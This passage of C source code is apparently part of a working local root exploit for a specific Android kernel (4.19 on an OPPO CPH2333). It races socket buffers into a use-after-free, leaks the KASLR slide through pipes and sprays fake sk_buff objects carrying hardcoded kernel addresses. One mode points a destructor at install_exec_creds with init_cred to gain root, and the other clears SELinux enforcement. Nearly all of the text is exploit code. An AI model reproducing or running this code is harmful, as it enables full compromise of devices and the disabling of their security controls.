			(void)pthread_join(v_thread_id, NULL);
		}
		if (q_started && !q_joined) {
			atomic_store_explicit(&q_lane.cancel, 1,
					      memory_order_release);
			atomic_store_explicit(&q_lane.go, 1, memory_order_release);
			(void)pthread_join(q_thread_id, NULL);
		}
		if (old_started && !old_joined) {
			atomic_store_explicit(&old.cancel, 1,
					      memory_order_release);
			atomic_store_explicit(&old.go, 1, memory_order_release);
			(void)pthread_join(old_thread_id, NULL);
			old_joined = true;
		}
		if (morphed) {
			unsigned int held = result->held_count;

			if (held >= DISTINCT_MAX_ATTEMPTS)
				distinct_quarantine("retained-round array exhausted",
						    false);
			result->held[held].victim_fd = victim_fd;
			result->held[held].q_fd = q_fd;
			result->held[held].old_fd = old.fd;
			result->held_count = held + 1U;
			result->quarantine_required = true;
			victim_fd = -1;
			q_fd = -1;
			old.fd = -1;
			continue;
		}
		if (q_fd >= 0)
			close(q_fd);
		if (victim_fd >= 0)
			close(victim_fd);
		if (old_started && old.fd >= 0)
			close(old.fd);
	}
	return stopping() ? ETIMEDOUT : EAGAIN;
}

static void distinct_progress(const char *fmt, ...)
{
	char body[384];
	char line[512];
	va_list ap;
	struct timespec ts;
	int length;
	int fd;
	ssize_t ignored;

	va_start(ap, fmt);
	vsnprintf(body, sizeof(body), fmt, ap);
	va_end(ap);
	clock_gettime(CLOCK_MONOTONIC, &ts);
	length = snprintf(line, sizeof(line), "P %ld.%06ld %s\n",
			   (long)ts.tv_sec, ts.tv_nsec / 1000L, body);
	if (length <= 0)
		return;
	if (length >= (int)sizeof(line))
		length = (int)sizeof(line) - 1;
	fd = open("/data/local/tmp/.uar419_progress.log",
		  O_WRONLY | O_CREAT | O_APPEND | O_CLOEXEC, 0666);
	if (fd >= 0) {
		ignored = write(fd, line, (size_t)length);
		(void)ignored;
		(void)fsync(fd);
		close(fd);
	}
	{
		char mirror[560];
		int mirror_length = snprintf(mirror, sizeof(mirror),
					    "diag progress: %s\n", body);
		if (mirror_length > 0) {
			if (mirror_length >= (int)sizeof(mirror))
				mirror_length = (int)sizeof(mirror) - 1;
			ignored = write(2, mirror, (size_t)mirror_length);
			(void)ignored;
		}
	}
}

static bool distinct_validate_slide(uint64_t leaked_ops, uint64_t *slide)
{
	uint64_t displacement;

	if (leaked_ops < DISTINCT_ANON_PIPE_BUF_OPS)
		return false;
	displacement = leaked_ops - DISTINCT_ANON_PIPE_BUF_OPS;
	if (displacement >= DISTINCT_KASLR_MAX ||
	    (displacement & (DISTINCT_KASLR_ALIGN - 1U)) != 0)
		return false;
	*slide = displacement;
	return true;
}

static void distinct_dump_progress_log(void)
{
	int fd = open("/data/local/tmp/.uar419_progress.log", O_RDONLY | O_CLOEXEC);
	char buffer[1024];
	ssize_t got;

	if (fd < 0)
		return;
	fprintf(stderr, "diag: ===== progress log begin =====\n");
	while ((got = read(fd, buffer, sizeof(buffer))) > 0) {
		ssize_t off = 0;

		while (off < got) {
			ssize_t wrote = write(2, buffer + off, (size_t)(got - off));

			if (wrote <= 0)
				break;
			off += wrote;
		}
	}
	close(fd);
	fprintf(stderr, "diag: ===== progress log end =====\n");
}

static int (*full_keeper_close_pipes)[2];
static unsigned int full_keeper_close_pipe_count;

static void full_keeper_set_pipes(int (*pipes)[2], unsigned int count)
{
	full_keeper_close_pipes = pipes;
	full_keeper_close_pipe_count = count;
}

static void distinct_spawn_fd_keeper(void)
{
	pid_t pid = fork();

	if (pid != 0)
		return;
	/* Leak-stage pipe rings are not hazardous sockets; close them in the
	 * keeper so failed runs do not pin pipe-user pages (which would make
	 * every later retry fail pipe allocation). */
	if (full_keeper_close_pipes != NULL) {
		unsigned int i;

		for (i = 0; i < full_keeper_close_pipe_count; i++) {
			if (full_keeper_close_pipes[i][0] >= 0)
				(void)close(full_keeper_close_pipes[i][0]);
			if (full_keeper_close_pipes[i][1] >= 0)
				(void)close(full_keeper_close_pipes[i][1]);
		}
	}
	/* Child keeps hazardous socket fds open forever so closing them on
	 * process exit cannot panic the kernel.  Leave the caller's session
	 * and process group so removing the task from recents cannot signal
	 * this process (which would close the fds and crash the kernel).
	 * Detach stdio so Java sees EOF from the parent and can re-enable
	 * the retry button. */
	alarm(0);
	(void)setsid();
	(void)signal(SIGHUP, SIG_IGN);
	(void)signal(SIGINT, SIG_IGN);
	(void)signal(SIGTERM, SIG_IGN);
	(void)signal(SIGALRM, SIG_IGN);
	{
		int null_fd = open("/dev/null", O_RDWR);

		if (null_fd >= 0) {
			(void)dup2(null_fd, 0);
			(void)dup2(null_fd, 1);
			(void)dup2(null_fd, 2);
			if (null_fd > 2)
				close(null_fd);
		}
	}
	for (;;)
		pause();
}

static _Noreturn void distinct_quarantine(const char *reason, bool success)
{
	alarm(0);
	if (success) {
		fprintf(stdout, "DONE reason=%s\n", reason);
	} else {
		fprintf(stderr, "FAIL reason=%s; process exiting without quarantine\n", reason);
		distinct_dump_progress_log();
	}
	fflush(NULL);
	if (!success)
		distinct_spawn_fd_keeper();
	_exit(success ? 0 : 1);
}


#include <sys/ipc.h>
#include <sys/msg.h>

#define FULL_LEAK_MAX_STAGES 24U
#define FULL_FINAL_MAX_STAGES 5U
#define FULL_GATE_ATTEMPTS_PER_STAGE 8U
#define FULL_GUARD_COUNT 1648U
#define FULL_PRE_GUARD_COUNT 1008U
#define FULL_FIRST_DRAIN_COUNT 448U
#define FULL_RECLAIM_CPU_COUNT 4U
#define FULL_RECLAIM_GUARDS_PER_CPU 140U
#define FULL_REMOTE_KICK_GUARDS_PER_CPU 65U
#define FULL_LOCAL_TAIL_GUARDS_PER_CPU 75U
#define FULL_DEFER_SETTLE_US 1000U
#define FULL_GUARD_BITMAP_WORDS ((FULL_GUARD_COUNT + 63U) / 64U)
#define FULL_QUEUE_COUNT 24576U
#define FULL_MESSAGES_PER_CPU 6144U
#define FULL_SPRAY_TOTAL (FULL_RECLAIM_CPU_COUNT * FULL_MESSAGES_PER_CPU)
#define FULL_FILLER_MAX_RX 48U
#define FULL_FILLER_MAX_PACKETS 768U
#define FULL_FILLER_PACKET_SIZE 80U
#define FULL_FILLER_SKB_TRUESIZE 768U
#define FULL_MESSAGE_TEXT_SIZE 440U
#define FULL_SPRAY_FAKE_OFFSET 184U
#define FULL_LEAK_LOST_SIZE 80U
#define FULL_LEAK_PIPE_COUNT 384U
#define FULL_LEAK_PIPE_SIZE 131072U
#define FULL_LEAK_RETIRED_PIPE_SIZE 16384

static const unsigned int full_leak_delay_us[FULL_LEAK_MAX_STAGES] = {
	8U, 7U, 6U, 5U, 4U, 9U, 10U, 3U,
	8U, 7U, 6U, 5U, 4U, 9U, 10U, 3U,
	8U, 7U, 6U, 5U, 4U, 9U, 10U, 3U
};

#define FULL_PROFILE_MODE "oppo-cph2333-4.19.157-perf+"
#define FULL_PROFILE_INSTALL_EXEC_CREDS UINT64_C(0xffffff80082e3110)
#define FULL_PROFILE_INIT_CRED UINT64_C(0xffffff800a52c588)
/* __sock_wfree(skb): refcount_sub_and_test(skb->truesize, &skb->sk->sk_wmem_alloc).
 * struct sock.sk_wmem_alloc is at offset 0x17c in this 4.19 arm64 kernel
 * (disassembly: add x1, x19, #380).  Subtracting 0x100 from the first
 * 32-bit word of struct selinux_state (0x01000100 -> 0x01000000) clears
 * only the enforcing byte and leaves a valid non-zero refcount. */
#define FULL_PROFILE_SOCK_WFREE UINT64_C(0xffffff80091657a8)
#define FULL_PROFILE_SELINUX_STATE UINT64_C(0xffffff800ad2a000)
#define FULL_SOCK_WMEM_ALLOC_OFFSET UINT64_C(0x16c)
#define FULL_SELINUX_ENFORCE_SUB UINT64_C(0x100)

struct full_socket_pair {
	int tx;
	int rx;
};

struct full_spray_message {
	unsigned char text[FULL_MESSAGE_TEXT_SIZE];
};

struct full_leak_stage {
	struct pair aux;
	struct distinct_aux_arg aux_argument;
	struct distinct_race_result race;
	pthread_t aux_thread;
	int (*pipes)[2];
	unsigned int pipes_made;
	unsigned int pipes_resized;
	unsigned int pipes_filled;
	unsigned int pipes_retired;
	bool aux_started;
	bool aux_joined;
	bool gate;
	bool candidate_valid;
};

struct full_exploit_stage {
	struct full_socket_pair *guards;
	struct distinct_race_result race;
	int queues[FULL_QUEUE_COUNT];
	int filler_rx[FULL_FILLER_MAX_RX];
	int filler_tx;
	int listener;
	unsigned int pairs_made;
	unsigned int queues_made;
	unsigned int messages_per_cpu;
	unsigned int filler_rx_made;
	unsigned int filler_queued;
	bool pre_armed;
	bool gate;
	bool post_armed;
	bool q_freed;
	bool guards_drained;
	bool sprayed;
	bool stale_purged;
};

_Static_assert(FULL_PRE_GUARD_COUNT < FULL_GUARD_COUNT,
	       "pre-guard split must leave tail guards");
_Static_assert(FULL_LEAK_MAX_STAGES + 2U * FULL_FINAL_MAX_STAGES ==
	       DISTINCT_FULL_PORT_SLOTS,
	       "leak, SELinux, and root stages must own disjoint port slots");
_Static_assert(FULL_GATE_ATTEMPTS_PER_STAGE <= DISTINCT_MAX_ATTEMPTS,
	       "per-stage gate attempts must fit retained-round storage");
_Static_assert(FULL_FIRST_DRAIN_COUNT < FULL_GUARD_COUNT,
	       "first drain must leave a second drain");
_Static_assert(FULL_FIRST_DRAIN_COUNT +
	       FULL_RECLAIM_CPU_COUNT * FULL_RECLAIM_GUARDS_PER_CPU ==
	       FULL_PRE_GUARD_COUNT,
	       "pre-guard tail must cover all reclaim CPUs");
_Static_assert(FULL_REMOTE_KICK_GUARDS_PER_CPU +
	       FULL_LOCAL_TAIL_GUARDS_PER_CPU ==
	       FULL_RECLAIM_GUARDS_PER_CPU,
	       "remote kick and local tail must cover each CPU reservation");
_Static_assert(FULL_RECLAIM_CPU_COUNT * FULL_MESSAGES_PER_CPU <=
	       FULL_QUEUE_COUNT,
	       "spray socket batches must fit the fd table");

_Static_assert(FULL_MESSAGE_TEXT_SIZE == 440U,
	       "SRv6 header length must match 440-byte option buffer");
_Static_assert(FULL_SPRAY_FAKE_OFFSET + 252U <= FULL_MESSAGE_TEXT_SIZE,
	       "fake skb/fclone fields must fit in option buffer");

static void full_init_race_result(struct distinct_race_result *race)
{
	memset(race, 0, sizeof(*race));
	race->victim_fd = -1;
	race->q_fd = -1;
	race->old_fd = -1;
}

static void full_init_leak_stage(struct full_leak_stage *stage)
{
	memset(stage, 0, sizeof(*stage));
	stage->aux.tx = -1;
	stage->aux.rx = -1;
	full_init_race_result(&stage->race);
	atomic_init(&stage->aux_argument.ready, 0);
	atomic_init(&stage->aux_argument.phase, 0);
	atomic_init(&stage->aux_argument.b_done, 0);
	atomic_init(&stage->aux_argument.release, 0);
	atomic_init(&stage->aux_argument.error, 0);
	stage->aux_argument.pair = &stage->aux;
}

static void full_init_exploit_stage(struct full_exploit_stage *stage)
{
	unsigned int i;

	memset(stage, 0, sizeof(*stage));
	stage->listener = -1;
	stage->filler_tx = -1;
	full_init_race_result(&stage->race);
	for (i = 0; i < FULL_QUEUE_COUNT; i++)
		stage->queues[i] = -1;
	for (i = 0; i < FULL_FILLER_MAX_RX; i++)
		stage->filler_rx[i] = -1;
}

static bool full_selinux_is_permissive(void)
{
	char value = '?';
	int fd = open("/sys/fs/selinux/enforce", O_RDONLY | O_CLOEXEC);

	if (fd < 0)
		return false;
	if (read(fd, &value, 1) != 1)
		value = '?';
	(void)close(fd);
	return value == '0';
}

static uint16_t full_stage_port_offset(bool final_stage, unsigned int index)
{
	unsigned int slot = final_stage ? index + FULL_LEAK_MAX_STAGES : index;

	return (uint16_t)(slot * 32U);
}

static void *full_leak_aux_thread(void *opaque)
{
	struct distinct_aux_arg *argument = opaque;
	unsigned char lost[FULL_LEAK_LOST_SIZE];
	unsigned char behind[OOO_LEN];
	unsigned char byte;
	int error_number;
	int phase;

	(void)pthread_setname_np(pthread_self(), "full-leak-aux");
	error_number = pin_current_thread(argument->cpu);
	if (error_number != 0)
		goto preparation_failure;
	memset(lost, 'L', sizeof(lost));
	memset(behind, 'B', sizeof(behind));
	error_number = send_once(argument->pair->tx, lost, sizeof(lost));
	if (error_number != 0)
		goto preparation_failure;
	atomic_store_explicit(&argument->ready, 1, memory_order_release);
	for (;;) {
		phase = atomic_load_explicit(&argument->phase,
					     memory_order_acquire);
		if (phase != 0)
			break;
		if (stopping()) {
			error_number = ETIMEDOUT;
			goto preparation_failure;
		}
		(void)distinct_futex_wait(&argument->phase, 0);
	}
	if (phase < 0) {
		atomic_store_explicit(&argument->b_done, 1,
				      memory_order_release);
		return NULL;
	}
	error_number = send_once(argument->pair->tx, behind, sizeof(behind));
	if (error_number == 0)
		(void)recv(argument->pair->rx, &byte, sizeof(byte),
			   MSG_PEEK | MSG_DONTWAIT);
	else
		atomic_store_explicit(&argument->error, error_number,
				      memory_order_release);
	atomic_store_explicit(&argument->b_done, 1, memory_order_release);
	while (atomic_load_explicit(&argument->release,
				    memory_order_acquire) == 0)
		(void)distinct_futex_wait(&argument->release, 0);
	return NULL;

preparation_failure:
	atomic_store_explicit(&argument->error,
			      error_number != 0 ? error_number : EIO,
			      memory_order_release);
	atomic_store_explicit(&argument->ready, 1, memory_order_release);
	atomic_store_explicit(&argument->b_done, 1, memory_order_release);
	return NULL;
}

static unsigned int full_resize_leak_pipes(int (*pipes)[2],
					   unsigned int made)
{
	unsigned int resized = 0;
	unsigned int i;

	for (i = 0; i < made && !stopping(); i++) {
		int size = fcntl(pipes[i][1], F_SETPIPE_SZ,
				 FULL_LEAK_PIPE_SIZE);

		if (size != FULL_LEAK_PIPE_SIZE)
			break;
		resized++;
	}
	return resized;
}

static unsigned int full_retire_failed_leak_pipes(int (*pipes)[2],
						  unsigned int made)
{
	unsigned int retired = 0;
	unsigned int i;

	for (i = 0; i < made; i++) {
		int size;

		do {
			size = fcntl(pipes[i][1], F_SETPIPE_SZ,
				     FULL_LEAK_RETIRED_PIPE_SIZE);
		} while (size < 0 && errno == EINTR);
		if (size == FULL_LEAK_RETIRED_PIPE_SIZE)
			retired++;
	}
	return retired;
}

static unsigned int full_close_retired_leak_pipes(
	struct full_leak_stage *stage)
{
	unsigned int closed = 0;

	full_keeper_set_pipes(NULL, 0U);
	unsigned int i;
	unsigned int endpoint;

	for (i = 0; i < stage->pipes_made; i++) {
		for (endpoint = 0; endpoint < 2U; endpoint++) {
			if (stage->pipes[i][endpoint] < 0)
				continue;
			if (close(stage->pipes[i][endpoint]) != 0)
				distinct_quarantine("retired leak pipe close failed",
						    false);
			stage->pipes[i][endpoint] = -1;
			closed++;
		}
	}
	free(stage->pipes);
	stage->pipes = NULL;
	return closed;
}

static int full_scan_leak_payload(int descriptor, uint64_t *candidate)
{
	unsigned char data[OOO_LEN];
	uint64_t words[3] = { 0, 0, 0 };
	ssize_t received;

	memset(data, 0, sizeof(data));
	received = recv(descriptor, data, sizeof(data),
			MSG_PEEK | MSG_DONTWAIT);
	if (received < 0)
		return errno;
	if (received < (ssize_t)sizeof(words))
		return ENODATA;
	memcpy(words, data, sizeof(words));
	*candidate = words[2];
	return 0;
}

static bool full_add_slide(uint64_t base, uint64_t slide, uint64_t *value)
{
	if (slide >= DISTINCT_KASLR_MAX || UINT64_MAX - base < slide)
		return false;
	*value = base + slide;
	return (*value >> 48) == UINT64_C(0xffff);
}

static void full_put_u32(unsigned char *data, size_t offset, uint32_t value)
{
	if (offset + sizeof(value) > FULL_MESSAGE_TEXT_SIZE)
		distinct_quarantine("fake u32 offset overflow", false);
	memcpy(data + offset, &value, sizeof(value));
}

static void full_put_u64(unsigned char *data, size_t offset, uint64_t value)
{
	if (offset + sizeof(value) > FULL_MESSAGE_TEXT_SIZE)
		distinct_quarantine("fake u64 offset overflow", false);
	memcpy(data + offset, &value, sizeof(value));
}

static void full_build_fake_message(struct full_spray_message *message,
				    uint64_t slide, bool selinux_mode)
{
	/* IPV6_2292PKTOPTIONS allocates sizeof(struct ipv6_txoptions) + 440
	 * bytes (= 504, kmalloc-512) and copies the whole 440-byte control
	 * buffer directly to option offset 64, without a transient memdup.
	 * The fake sk_buff sits at object offset 248 (= sk_buff_fclones.skb2),
	 * i.e. control-buffer offset 184.
	 *
	 * A single cmsghdr (cmsg_len=440) carries an obsolete type-2 routing
	 * header so ip6_datagram_send_ctl() accepts it without CAP_NET_RAW and
	 * without parsing beyond the 20-byte header.  Bytes at fake+184 onward
	 * are never inspected by the cmsg parser.
	 *
	 * Instead of committing the fake sk_buff as a cred (which would
	 * leave cred.process_keyring aliased to commit_creds and crash on
	 * the first prepare_creds()), point sk_buff.destructor at
	 * install_exec_creds() and overlap a fake linux_binprm whose
	 * bprm->cred (+0xb0) is the static init_cred.  install_exec_creds
	 * then commits init_cred: a clean uid=0, full-cap cred with NULL
	 * keyrings and a valid SELinux security blob.  For init_cred,
	 * selinux_bprm_committing_creds/committed_creds return early
	 * because sid == osid == SECINITSID_KERNEL. */
	const size_t fake = FULL_SPRAY_FAKE_OFFSET;
	uint64_t first_symbol;
	uint64_t second_symbol;

	if (selinux_mode) {
		if (!full_add_slide(FULL_PROFILE_SOCK_WFREE, slide,
				    &first_symbol) ||
		    !full_add_slide(FULL_PROFILE_SELINUX_STATE, slide,
				    &second_symbol))
			distinct_quarantine("SELinux symbol relocation overflow",
					    false);
		if (second_symbol < FULL_SOCK_WMEM_ALLOC_OFFSET)
			distinct_quarantine("SELinux state relocation underflow",
					    false);
		/* fake sk_buff.sk = selinux_state - offsetof(struct sock,
		 * sk_wmem_alloc), so &sk->sk_wmem_alloc == &selinux_state. */
		second_symbol -= FULL_SOCK_WMEM_ALLOC_OFFSET;
	} else {
		if (!full_add_slide(FULL_PROFILE_INSTALL_EXEC_CREDS, slide,
				    &first_symbol) ||
		    !full_add_slide(FULL_PROFILE_INIT_CRED, slide,
				    &second_symbol))
			distinct_quarantine("signed symbol relocation overflow",
					    false);
	}

	memset(message, 0, sizeof(*message));
	/* struct cmsghdr + one obsolete type-2 IPv6 routing header. */
	full_put_u64(message->text, 0U, (uint64_t)FULL_MESSAGE_TEXT_SIZE);
	full_put_u32(message->text, 8U, (uint32_t)IPPROTO_IPV6);
	full_put_u32(message->text, 12U, 5U); /* IPV6_2292RTHDR */
	message->text[16] = 0U; /* nexthdr */
	message->text[17] = 2U; /* hdrlen: (2 + 1) * 8 = 24 */
	message->text[18] = 2U; /* IPV6_SRCRT_TYPE_2 */
	message->text[19] = 1U; /* segments_left == hdrlen >> 1 */

	/* sk_buff.rbnode (fake+0..23) = {parent_color=3, right=0, left=0} */
	full_put_u64(message->text, fake + 0U, 3U);
	if (selinux_mode) {
		/* sk_buff.sk (4.19 offset 0x18) = selinux_state - 0x17c */
		full_put_u64(message->text, fake + 24U, second_symbol);
		/* sk_buff.destructor (4.19 offset 0x60) = __sock_wfree */
		full_put_u64(message->text, fake + 96U, first_symbol);
		/* sk_buff.truesize (4.19 offset 0xf0) = 0x100 */
		full_put_u32(message->text, fake + 240U,
			     (uint32_t)FULL_SELINUX_ENFORCE_SUB);
	} else {
		/* sk_buff.destructor (4.19 offset 0x60) = install_exec_creds */
		full_put_u64(message->text, fake + 96U, first_symbol);
		/* fake linux_binprm.cred at offset 0xb0 = init_cred */
		full_put_u64(message->text, fake + 176U, second_symbol);
	}
	/* sk_buff.head (fake+224) stays 0 so skb_release_data is skipped.
	 * sk_buff.fclone (byte 0x8e, bits 2..3) = 2 (SKB_FCLONE_CLONE).
	 * sk_buff.users (fake+244) = 1 so skb_unref lets kfree_skb proceed.
	 * fclone_ref at object+496 -> fake+248; 2 -> dec to 1. */
	message->text[fake + 142U] = 8U;
	full_put_u32(message->text, fake + 244U, 1U);
	full_put_u32(message->text, fake + 248U, 2U);
}

static unsigned int full_open_fd_count(void)
{
	DIR *directory;
	struct dirent *entry;
	unsigned int count = 0;
	int directory_fd;

	directory = opendir("/proc/self/fd");
	if (directory == NULL)
		return 0;
	directory_fd = dirfd(directory);
	while ((entry = readdir(directory)) != NULL) {
		char *end = NULL;
		long value;

		if (entry->d_name[0] == '.')
			continue;
		errno = 0;
		value = strtol(entry->d_name, &end, 10);
		if (errno != 0 || end == entry->d_name || *end != '\0')
			continue;
		if ((int)value == directory_fd)
			continue;
		count++;
	}
	closedir(directory);
	return count;
}

static unsigned int full_queue_fd_budget(void)
{
	struct rlimit limit;
	uint64_t descriptors;
	uint64_t open_fds;
	uint64_t reserved = 2U * FULL_GUARD_COUNT + 1U +
		FULL_FILLER_MAX_RX + 1U + 160U;

	if (getrlimit(RLIMIT_NOFILE, &limit) != 0)
		return 0;
	if (limit.rlim_cur < limit.rlim_max) {
		limit.rlim_cur = limit.rlim_max;
		if (setrlimit(RLIMIT_NOFILE, &limit) != 0)
			return 0;
	}
	descriptors = limit.rlim_cur == RLIM_INFINITY ?
		UINT64_C(1000000) : (uint64_t)limit.rlim_cur;
	open_fds = full_open_fd_count();
	if (descriptors <= open_fds + reserved + 256U)
		return 0;
	descriptors -= open_fds + reserved;
	if (descriptors > FULL_QUEUE_COUNT)
		descriptors = FULL_QUEUE_COUNT;
	descriptors &= ~UINT64_C(3);
	return (unsigned int)descriptors;
}

static int full_create_queues(struct full_exploit_stage *stage,
			      unsigned int requested)
{
	unsigned int i;
	int fd;

	if (requested > FULL_QUEUE_COUNT)
		return EINVAL;
	stage->messages_per_cpu = requested / FULL_RECLAIM_CPU_COUNT;
	requested = stage->messages_per_cpu * FULL_RECLAIM_CPU_COUNT;
	for (i = 0; i < requested; i++) {
		fd = socket(AF_INET6, SOCK_DGRAM | SOCK_CLOEXEC, 0);
		if (fd < 0)
			return errno;
		stage->queues[stage->queues_made++] = fd;
	}
	return 0;
}

/* Queue plain (unaccounted) kmalloc-512 skb data buffers on loopback UDP
 * receive queues just before the target fclone slab is returned to buddy.
 * Every datagram of 80 bytes has hh_len + IP + UDP + payload <= 192 bytes,
 * so its head allocation is a 512-byte kmalloc object (GFP_KERNEL, no
 * __GFP_ACCOUNT).  Keeping the receive queues unread drains kmalloc-512
 * partial slabs and flc0 order-2 buddy blocks ahead of the target page. */
static int full_prefill_kmalloc512(struct full_exploit_stage *stage)
{
	unsigned char payload[FULL_FILLER_PACKET_SIZE];
	unsigned int i;
	int tx;

	stage->filler_queued = 0;
	memset(payload, 'F', sizeof(payload));
	tx = socket(AF_INET, SOCK_DGRAM | SOCK_CLOEXEC, 0);
	if (tx < 0)
		return errno;
	stage->filler_tx = tx;
	for (i = 0; i < FULL_FILLER_MAX_RX; i++) {
		struct sockaddr_in address;
		socklen_t address_length = sizeof(address);
		unsigned int queued;
		unsigned int packets;
		int actual_rcvbuf = 0;
		socklen_t option_length = sizeof(actual_rcvbuf);
		int large_rcvbuf = 1 << 20;
		int rx;

		rx = socket(AF_INET, SOCK_DGRAM | SOCK_CLOEXEC, 0);
		if (rx < 0)
			return errno;
		stage->filler_rx[i] = rx;
		stage->filler_rx_made = i + 1U;
		(void)setsockopt(rx, SOL_SOCKET, SO_RCVBUF,
				 &large_rcvbuf, sizeof(large_rcvbuf));
		if (getsockopt(rx, SOL_SOCKET, SO_RCVBUF, &actual_rcvbuf,
			       &option_length) != 0)
			actual_rcvbuf = 212992;
		memset(&address, 0, sizeof(address));
		address.sin_family = AF_INET;
		address.sin_addr.s_addr = htonl(INADDR_LOOPBACK);
		address.sin_port = 0;
		if (bind(rx, (struct sockaddr *)&address, sizeof(address)) != 0)
			return errno;
		if (getsockname(rx, (struct sockaddr *)&address,
				&address_length) != 0)
			return errno;
		queued = actual_rcvbuf > 0 ?
			(unsigned int)actual_rcvbuf / FULL_FILLER_SKB_TRUESIZE : 0U;
		if (queued > FULL_FILLER_MAX_PACKETS)
			queued = FULL_FILLER_MAX_PACKETS;
		packets = queued + 24U;
		while (packets-- != 0U) {
			ssize_t sent = sendto(tx, payload, sizeof(payload),
					      MSG_DONTWAIT | MSG_NOSIGNAL,
					      (struct sockaddr *)&address,
					      sizeof(address));

			if (sent < 0 && errno == EINTR)
				continue;
			if (sent < 0 && (errno == EAGAIN ||
					 errno == ENOBUFS))
				continue;
			if (sent != (ssize_t)sizeof(payload))
				break;
		}
		stage->filler_queued += queued;
	}
	return 0;
}

static void full_log_slabinfo(const char *tag)
{
	FILE *file = fopen("/proc/slabinfo", "r");
	char line[512];
	unsigned long fclone_active = 0, fclone_num = 0;
	unsigned long fclone_slabs = 0;
	unsigned long k512_active = 0, k512_num = 0, k512_slabs = 0;
	int saved_errno;

	if (file == NULL) {
		saved_errno = errno;
		distinct_progress("slabdiag %s unreadable errno=%d", tag,
				   saved_errno);
		return;
	}
	while (fgets(line, sizeof(line), file) != NULL) {
		char name[32];
		unsigned long active, num, size, per_slab, pages_per_slab;
		unsigned long active_slabs, num_slabs;

		if (sscanf(line,
			   "%31s %lu %lu %lu %lu %lu : tunables %*u %*u %*u : slabdata %lu %lu",
			   name, &active, &num, &size, &per_slab,
			   &pages_per_slab, &active_slabs, &num_slabs) < 8)
			continue;
		if (strcmp(name, "skbuff_fclone_cache") == 0) {
			fclone_active = active;
			fclone_num = num;
			fclone_slabs = num_slabs;
		} else if (strcmp(name, "kmalloc-512") == 0) {
			k512_active = active;
			k512_num = num;
			k512_slabs = num_slabs;
		}
	}
	fclose(file);
	distinct_progress("slabdiag %s fclone_active=%lu fclone_num=%lu fclone_slabs=%lu k512_active=%lu k512_num=%lu k512_slabs=%lu",
			   tag, fclone_active, fclone_num, fclone_slabs,
			   k512_active, k512_num, k512_slabs);
}

static int full_spray_messages(struct full_exploit_stage *stage,
			       uint64_t slide, bool selinux_mode,
			       unsigned int first_queue,
			       unsigned int message_count, unsigned int *sent)
{
	struct full_spray_message message;
	unsigned int message_index;

	*sent = 0;
	if (first_queue > stage->queues_made ||
	    message_count > stage->queues_made - first_queue)
		return EINVAL;
	full_build_fake_message(&message, slide, selinux_mode);
	for (message_index = 0; message_index < message_count;
	     message_index++) {
		int fd = stage->queues[first_queue + message_index];

		if (setsockopt(fd, IPPROTO_IPV6, 6 /* IPV6_2292PKTOPTIONS */,
			       message.text, sizeof(message.text)) != 0)
			return errno;
		(*sent)++;
	}
	return 0;
}

static int full_make_listener(struct full_exploit_stage *stage,
			      struct sockaddr_in *address)
{
	struct sockaddr_in local;
	socklen_t length = sizeof(local);
	int fd;
	int error_number;
	int one = 1;

	memset(&local, 0, sizeof(local));
	local.sin_family = AF_INET;
	local.sin_addr.s_addr = htonl(INADDR_LOOPBACK);
	fd = socket(AF_INET, SOCK_STREAM | SOCK_CLOEXEC, 0);
	if (fd < 0)
		return errno;
	stage->listener = fd;
	error_number = set_integer_option(fd, SOL_SOCKET, SO_REUSEADDR, one);
	if (error_number != 0)
		return error_number;
	if (bind(fd, (struct sockaddr *)&local, sizeof(local)) != 0)
		return errno;
	if (listen(fd, 64) != 0)
		return errno;
	if (getsockname(fd, (struct sockaddr *)&local, &length) != 0)
		return errno;
	*address = local;
	return 0;
}

static int full_establish_pair(struct full_exploit_stage *stage,
			       const struct sockaddr_in *address,
			       unsigned int index)
{
	struct full_socket_pair *pair = &stage->guards[index];
	int error_number;

	pair->tx = socket(AF_INET, SOCK_STREAM | SOCK_CLOEXEC, 0);
	if (pair->tx < 0)
		return errno;
	error_number = set_integer_option(pair->tx, IPPROTO_TCP, TCP_NODELAY, 1);
	if (error_number != 0)
		return error_number;
	if (connect(pair->tx, (const struct sockaddr *)address,
		    sizeof(*address)) != 0)
		return errno;
	pair->rx = accept4(stage->listener, NULL, NULL, SOCK_CLOEXEC);
	if (pair->rx < 0)
		return errno;
	error_number = set_integer_option(pair->rx, IPPROTO_TCP, TCP_NODELAY, 1);
	if (error_number != 0)
		return error_number;
	stage->pairs_made++;
	return 0;
}

static int full_wait_guards_held(struct full_socket_pair *guards,
				 unsigned int first, unsigned int end)
{
	uint64_t settled[FULL_GUARD_BITMAP_WORDS];
	uint64_t deadline_ns = deadline_after_ms(5000U);
	unsigned int remaining = end - first;
	unsigned int i;

	memset(settled, 0, sizeof(settled));
	while (remaining != 0U) {
		for (i = first; i < end; i++) {
			struct tcp_info information;
			socklen_t size = sizeof(information);
			unsigned int bit = i - first;
			uint64_t mask = UINT64_C(1) << (bit & 63U);
			int queued = 0;

			if ((settled[bit >> 6] & mask) != 0U)
				continue;
			memset(&information, 0, sizeof(information));
			if (ioctl(guards[i].rx, FIONREAD, &queued) != 0)
				return errno;
			if (getsockopt(guards[i].tx, IPPROTO_TCP, TCP_INFO,
				       &information, &size) != 0)
				return errno;
			if (queued == 1 && information.tcpi_unacked == 0U) {
				settled[bit >> 6] |= mask;
				remaining--;
			}
		}
		if (remaining == 0U)
			break;
		if (interrupted != 0 || monotonic_ns() >= deadline_ns)
			return ETIMEDOUT;
		sched_yield();
	}
	return 0;
}

static int full_arm_guards(struct full_socket_pair *guards,
			   unsigned int first, unsigned int end)
{
	unsigned int i;
	int error_number;

	for (i = first; i < end; i++) {
		unsigned char byte = (unsigned char)i;

		error_number = send_once(guards[i].tx, &byte, sizeof(byte));
		if (error_number != 0)
			return error_number;
	}
	return full_wait_guards_held(guards, first, end);
}

static int full_drain_guard(struct full_socket_pair *pair)
{
	uint64_t deadline_ns = deadline_after_ms(2000U);
	unsigned char byte;

	for (;;) {
		ssize_t received = recv(pair->rx, &byte, sizeof(byte),
					MSG_DONTWAIT);

		if (received == 1)
			return 0;
		if (received < 0 && (errno == EINTR || errno == EAGAIN ||
				     errno == EWOULDBLOCK)) {
			if (interrupted != 0 || monotonic_ns() >= deadline_ns)
				return ETIMEDOUT;
			sched_yield();
			continue;
		}
		return received < 0 ? errno : ECONNRESET;
	}
}

static int full_drain_guards(struct full_socket_pair *guards,
			     unsigned int first, unsigned int end)
{
	unsigned int i;
	int error_number;

	for (i = first; i < end; i++) {
		error_number = full_drain_guard(&guards[i]);
		if (error_number != 0)
			return error_number;
	}
	return 0;
}

static int full_drain_guards_reverse(struct full_socket_pair *guards,
				     unsigned int first,
